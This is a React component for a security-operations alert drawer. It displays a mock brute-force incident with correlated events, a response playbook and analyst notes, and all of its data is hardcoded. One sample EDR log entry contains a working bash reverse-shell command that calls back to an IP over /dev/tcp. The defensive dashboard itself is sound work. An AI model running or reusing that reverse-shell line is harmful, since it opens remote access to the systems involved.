import { X, ChevronDown, Copy, RotateCcw, Check, Play, Download } from 'lucide-react';
import './AlertDrawer.css';

interface AlertDrawerProps {
  isOpen: boolean;
  onClose: () => void;
}

export function AlertDrawer({ isOpen, onClose }: AlertDrawerProps) {
  if (!isOpen) return null;

  return (
    <div className="drawer-overlay" onClick={onClose}>
      <div className="drawer-container sev-critical" onClick={e => e.stopPropagation()}>
        
        {/* FIXED HEADER */}
        <div className="drawer-header">
          <div className="drawer-header-left">
            <div className="drawer-title-row">
              <span className="sev-badge badge-critical">CRITICAL</span>
              <h2 className="drawer-title">Brute Force Attempt</h2>
            </div>
            <div className="drawer-subtitle">
              <span className="mono-id">#INC-A4F2</span> &middot; Opened 14 min ago
            </div>
          </div>
          <div className="drawer-header-right">
            <button className="dropdown-btn status-investigating">
              <span className="dot dot-medium"></span> Investigating <ChevronDown size={14} />
            </button>
            <button className="outlined-btn">Assign to me</button>
            <button className="close-btn" onClick={onClose}><X size={20} /></button>
          </div>
        </div>

        {/* SCROLLABLE BODY */}
        <div className="drawer-scroll-area">
          
          {/* QUICK FACTS */}
          <div className="quick-facts-bar">
            <div className="fact-chip">
              <span className="fact-label">Source:</span>
              <span className="fact-value mono-val">192.168.1.42</span>
            </div>
            <div className="fact-chip">
              <span className="fact-label">Target:</span>
              <span className="fact-value">Core Banking</span>
            </div>
            <div className="fact-chip">
              <span className="fact-label">Duration:</span>
              <span className="fact-value">47 min</span>
            </div>
            <div className="fact-chip">
              <span className="fact-label">Signals:</span>
              <span className="fact-value">142 events</span>
            </div>
          </div>

          {/* INTEL TAGS */}
          <div className="drawer-section mt-4">
            <div className="tags-row">
              <span className="intel-pill">T1110 Brute Force</span>
              <span className="intel-pill">T1078 Valid Accounts</span>
              <span className="intel-pill pill-outlined">CVE-2024-1234</span>
              <span className="intel-pill pill-critical">9.1 CRITICAL</span>
            </div>
          </div>

          {/* TIMELINE */}
          <div className="drawer-section">
            <div className="section-header">
              <h3 className="section-title">CORRELATED EVENTS (23)</h3>
              <span className="section-sub">Across EDR &middot; IAM &middot; Firewall</span>
            </div>
            <div className="timeline">
              {/* Event 1 */}
              <div className="timeline-item">
                <div className="timeline-line"></div>
                <div className="timeline-dot dot-purple"></div>
                <div className="timeline-content">
                  <div className="timeline-top">
                    <span className="timeline-time">14:09:32</span>
                    <span className="timeline-event-name">Failed SSH Login</span>
                    <span className="sys-tag">IAM</span>
                  </div>
                  <div className="timeline-desc">47th attempt from same IP</div>
                </div>
              </div>
              {/* Event 2 */}
              <div className="timeline-item">
                <div className="timeline-line"></div>
                <div className="timeline-dot dot-blue"></div>
                <div className="timeline-content">
                  <div className="timeline-top">
                    <span className="timeline-time">14:11:05</span>
                    <span className="timeline-event-name">Firewall Rule Bypass Attempt</span>
                    <span className="sys-tag">Firewall</span>
                  </div>
                  <div className="timeline-desc">Blocked traffic matching signature SSH-019</div>
                </div>
              </div>
              {/* Event 3 (Expanded) */}
              <div className="timeline-item">
                <div className="timeline-dot dot-red"></div>
                <div className="timeline-content">
                  <div className="timeline-top">
                    <span className="timeline-time">14:12:44</span>
                    <span className="timeline-event-name">Suspicious Process Execution</span>
                    <span className="sys-tag">EDR</span>
                  </div>
                  <div className="timeline-desc">Reverse shell script launched from /tmp</div>
                  <div className="raw-log-box">
                    <button className="copy-btn"><Copy size={12} /></button>
                    <pre className="raw-log-text">
{`{
  "timestamp": "2024-10-24T14:12:44Z",
  "process": "/bin/bash -i >& /dev/tcp/192.168.1.42/4444 0>&1",
  "parent": "sshd",
  "user": "root",
  "action": "EXECVE"
}`}
                    </pre>
                  </div>
                </div>
              </div>
            </div>
          </div>

          {/* PLAYBOOK */}
          <div className="drawer-section playbook-section">
            <div className="section-header">
              <h3 className="section-title play-title">⚡ RESPONSE PLAYBOOK</h3>
              <div className="ai-meta">
                <span>Ollama &middot; Mistral 7B</span>
                <button className="ghost-button playbook-regen"><RotateCcw size={12} /> Regenerate</button>
              </div>
            </div>
            
            <div className="playbook-steps">
              {/* Step 1 */}
              <div className="playbook-step active">
                <div className="step-number">01</div>
                <div className="step-content">
                  <div className="step-title">Isolate affected endpoint</div>
                  <div className="step-desc">Block IP 192.168.1.42 immediately at firewall level</div>
                  <div className="code-block">
                    <button className="copy-btn"><Copy size={12} /></button>
                    <code>$ firewall-cmd --add-rich-rule \
  'rule family=ipv4 \
  source address=192.168.1.42 drop'</code>
                  </div>
                  <div className="step-actions">
                    <button className="check-btn"><Check size={14} /> Mark Complete</button>
                  </div>
                </div>
              </div>
              
              {/* Step 2 */}
              <div className="playbook-step">
                <div className="step-number-outline">02</div>
                <div className="step-content">
                  <div className="step-title">Reset compromised credentials</div>
                  <div className="step-desc">Force password reset for any potentially exposed accounts</div>
                </div>
              </div>

              {/* Step 3 */}
              <div className="playbook-step">
                <div className="step-number-outline">03</div>
                <div className="step-content">
                  <div className="step-title">Preserve forensic evidence</div>
                  <div className="code-block">
                    <button className="copy-btn"><Copy size={12} /></button>
                    <code>$ crowdstrike-cli evidence gather --host core-banking-srv</code>
                  </div>
                </div>
              </div>

              {/* Progress */}
              <div className="playbook-progress">
                <div className="progress-bar-bg"><div className="progress-bar-fill" style={{ width: '37%' }}></div></div>
                <span className="progress-text">3 of 8 steps completed</span>
              </div>
            </div>
          </div>

          {/* ANALYST NOTES */}
          <div className="drawer-section notes-section">
            <h3 className="section-title text-uppercase">ANALYST NOTES</h3>
            <div className="note-input-container">
              <textarea placeholder="Add investigation notes..." className="note-textarea"></textarea>
              <div className="note-actions">
                <button className="submit-note-btn">Submit Note</button>
              </div>
            </div>

            <div className="notes-thread">
              <div className="note-item">
                <div className="note-header">
                  <div className="note-avatar">GM</div>
                  <span className="note-author">Gautham M.</span>
                  <span className="note-time">12 min ago</span>
                </div>
                <div className="note-text">
                  Confirmed brute force from known bad actor IP
                </div>
              </div>
              <div className="note-divider"></div>
            </div>
          </div>

        </div>

        {/* FIXED FOOTER */}
        <div className="drawer-footer">
          <button className="action-btn-primary full-width"><Play size={14} fill="currentColor" /> Execute Automated Response</button>
          <div className="footer-sub-actions">
            <button className="action-btn-danger"><X size={14} /> Mark as False Positive</button>
            <button className="action-btn-ghost"><Download size={14} /> Export Incident Report</button>
          </div>
        </div>

      </div>
    </div>
  );
}
